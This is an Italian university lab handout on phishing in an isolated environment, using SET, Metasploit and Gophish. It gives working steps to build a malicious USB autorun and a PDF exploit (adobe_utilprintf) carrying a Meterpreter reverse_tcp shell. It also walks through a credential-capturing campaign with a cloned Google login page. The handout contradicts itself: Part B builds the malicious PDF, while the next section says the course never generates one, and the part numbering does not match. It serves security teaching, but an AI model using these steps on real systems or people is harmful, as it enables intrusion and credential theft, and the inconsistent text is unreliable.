# Laboratorio di Phishing — Dispensa per studenti

*Laurea Magistrale in Informatica · Laboratorio in tre parti: ingegneria sociale con SET, creazione di un documento malevolo con Metasploit, e campagna di phishing con Gophish + Mailpit

## Obiettivi del laboratorio

Al termine di questa sessione lo studente sa costruire e analizzare una campagna di phishing completa in un ambiente isolato e autorizzato, e sa riconoscerne gli indicatori per progettare le difese.

Risultati di apprendimento attesi:

- Descrivere la _kill chain_ del phishing: pretexting, consegna, raccolta delle credenziali, riuso.
- Configurare e usare SET, Metasploit e Gophish per un'intera campagna (gruppo bersaglio, template, landing page, invio, tracking).

Il laboratorio si svolge in coppia su una VM Kali Linux 2026.3 (ARM64 o amd64 a seconda dell'hardware) ed è diviso in tre parti: la **Parte A** usa SET per una dimostrazione di ingegneria sociale (circa 25–30 minuti), la parte B fa creare un documento pdf malevolo con metasploit e ne esamina il contenuto, la **Parte C** costruisce una campagna di phishing completa con Gophish.

## Prerequisiti e ambiente di laboratorio

| Componente                               | Ruolo                          | Note                     |
| ---------------------------------------- | ------------------------------ | ------------------------ |
| VM Kali 2026.3                           | Server attaccante              | Gophish + SET installati |
| Mailpit (cattura-email locale)           | Riceve le email della campagna |
| Verifica dei prerequisiti sulla VM Kali: |

```

# cattura-email locale Mailpit:
curl -sL https://raw.githubusercontent.com/axllent/mailpit/develop/install.sh | sudo bash
```

Avvia Mailpit con il comando `mailpit`: ascolta SMTP su `127.0.0.1:1025` e raccoglie le email in una webmail su `http://localhost:8025`, dove nella Fase 4 potrai analizzare header e sorgente grezza. In Gophish imposterai il Sending Profile proprio verso `127.0.0.1:1025`, senza autenticazione.

## Parte A — Ingegneria sociale con SET

Nella prima parte userai il **Social-Engineer Toolkit (SET)** per una dimostrazione rapida di attacchi di quishing e creare una chiavetta usb infetta.

## QR code malevolo con SET (quishing)

Molte campagne moderne consegnano il link tramite un **QR code** (il cosiddetto _quishing_), perché aggira i filtri che analizzano gli URL testuali e sposta l'apertura sullo smartphone, fuori dai controlli aziendali. SET genera il QR a partire da un URL: non c'è codice eseguibile, solo la codifica di un indirizzo.

Procedura:

1. Avvia `sudo setoolkit`.
2. Scegli **1) Social-Engineering Attacks**, poi il modulo **QRCode Generator Attack Vector**.
3. Inserisci l'URL della **pagina di login fittizia** del laboratorio (la stessa landing page di Gophish o del site cloner).
4. SET salva un'immagine PNG del QR; aprila dalla vittima con il lettore del telefono o un reader sulla VM e verifica che porti alla landing page.

## Chiavetta USB Infetta

Dal menu’ principale di SET selezionare l’opzione 3) Infectious Media Generator.

Poi Selezionare Opzione 1 – File Format Exploits

Specificare indirizzo IP della macchina Kali Linux

Selezionare Opzione 13 – Adobe PDF Embedded Social Engineering

Selezionare Opzione 2 – Use built-in BLANK PDF for attack

Selezionare opzione 5 – Windows Meterpreter Reverse_TCP (x64)

Lasciare come indirizzo IP e porta di default

Esaminiamo il contenuto della cartella /root/.set/autorun. Copiamola sotto la cartella Scrivania con il seguente comando

# sudo cp -R /root/.set/autorun ~/Scrivania

## Parte B — Creazione di un documento pdf malevolo con Metasploit

Lanciare Metasploit dal terminale digitando

msfconsole

Dopo di che possiamo creare un documento PDF malevolo con il seguente comando:

use exploit/windows/fileformat/adobe_utilprintf
set FILENAME <nome da dare al documento PDF>
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <IP Kali VM>
set LPORT 4455
show options
exploit

Il documento PDF malevolo viene creato all’interno della cartella /root/.msf4/local/.pdf

## Analisi di un PDF sospetto con pdfid e pdf-parser

Non generiamo il PDF malevolo con Metasploit: produrre un payload funzionante è creazione di malware ed esce dagli obiettivi del corso. Per imparare l'analisi basta un campione documentato già disponibile.

**1. Triage con pdfid** — segnala la presenza di elementi potenzialmente pericolosi:

```
pdfid.py sospetto.pdf
```

Cercate i contatori diversi da zero per `/OpenAction` e `/AA` (esecuzione automatica all'apertura), `/JavaScript` e `/JS` (codice), `/Launch` (avvio di comandi esterni), `/EmbeddedFile` (file annidati). Un PDF "onesto" di norma non ha nulla di tutto ciò.

**2. Ispezione con pdf-parser** — si entra negli oggetti segnalati senza eseguirli:

```
pdf-parser.py sospetto.pdf                              # panoramica degli oggetti
pdf-parser.py --search JavaScript sospetto.pdf          # trova gli oggetti con JS
pdf-parser.py --object <N> sospetto.pdf                 # mostra l'oggetto N
pdf-parser.py --object <N> --filter --raw sospetto.pdf  # decomprime lo stream
```

Seguite la catena: dall'`/OpenAction` all'oggetto `/JavaScript`, fino allo stream che contiene lo script, decomprimendolo con `--filter`. Annotate cosa _farebbe_ lo script, senza mai eseguirlo.

Strumento di supporto: `peepdf` offre un'analisi interattiva simile, utile per approfondire.

## Parte C — Campagna di phishing con Gophish e Mailpit

Nella seconda parte costruisci una campagna completa e misurabile con Gophish, usando Mailpit come cattura-email locale. A differenza della demo con SET, qui ottieni il tracking dell'intero imbuto (invio, apertura, click, credenziali). Segui le quattro fasi seguenti.

## Fase 1 — Avvio di Gophish

Obiettivo: avviare il server e orientarsi nella dashboard prima di costruire la campagna.

1. Avvia Gophish:

   ```
   gophish-start

   ```

2. Nel log di avvio leggi l'URL dell'interfaccia di amministrazione (tipicamente `https://127.0.0.1:3333`) e la **password temporanea** generata al primo avvio.
3. Apri l'URL nel browser della VM, accetta il certificato autofirmato, accedi come `admin` e cambia la password.
4. Osserva le cinque sezioni della dashboard: **Campaigns**, **Users & Groups**, **Email Templates**, **Landing Pages**, **Sending Profiles**. Sono esattamente i pezzi della kill chain.

## Fase 2 — Costruzione della campagna

Si costruiscono i quattro pezzi nell'ordine della kill chain.

1. **Sending Profile** — configura l'SMTP verso il mail server locale del laboratorio (host 127.0.0.1 e porta 1025 di Mailpit, nessun server esterno). Usa il pulsante _Send Test Email_ per verificare che l'email arrivi.
2. **Users & Groups** — crea un gruppo con 2–3 destinatari **fittizi** (es. `mario.rossi@lab.local`). Discuti perché in una campagna reale questa lista è il risultato della fase di ricognizione (OSINT).
3. **Email Template** — scrivi l'email esca. Mentre la scrivi, annota gli **indicatori** che stai inserendo:
   - senso di urgenza ("il tuo account sarà sospeso");
   - mittente che imita un servizio noto;
   - un link il cui testo visibile differisce dall'URL reale (`{{.URL}}`);
   - la variabile `{{.Tracker}}` per sapere se l'email viene aperta.
4. **Landing Page** — importa o clona una pagina di login fittizia, abilita _Capture Submitted Data_ e _Capture Passwords_, e imposta il redirect verso una pagina innocua dopo l'invio (così la vittima non si insospettisce). Usa /usr/share/set/src/html/templates/google

Alla fine hai tutti i mattoni pronti per lanciare la campagna nella fase successiva.

## Fase 3 — Lancio e osservazione

1. In **Campaigns** crea una nuova campagna collegando il template, la landing page, il sending profile e il gruppo creati.
2. Imposta l'**URL** che gli studenti-vittima useranno (l'indirizzo della VM Gophish nella rete host-only) e lancia.
3. Ora cambiate ruolo: dalla VM vittima aprite l'email ricevuta nella webmail di Mailpit, cliccate il link e inserite credenziali **finte** nella landing page.
4. Tornate alla dashboard e osservate la **timeline della campagna** aggiornarsi in tempo reale: _Email Sent → Email Opened → Clicked Link → Submitted Data_.
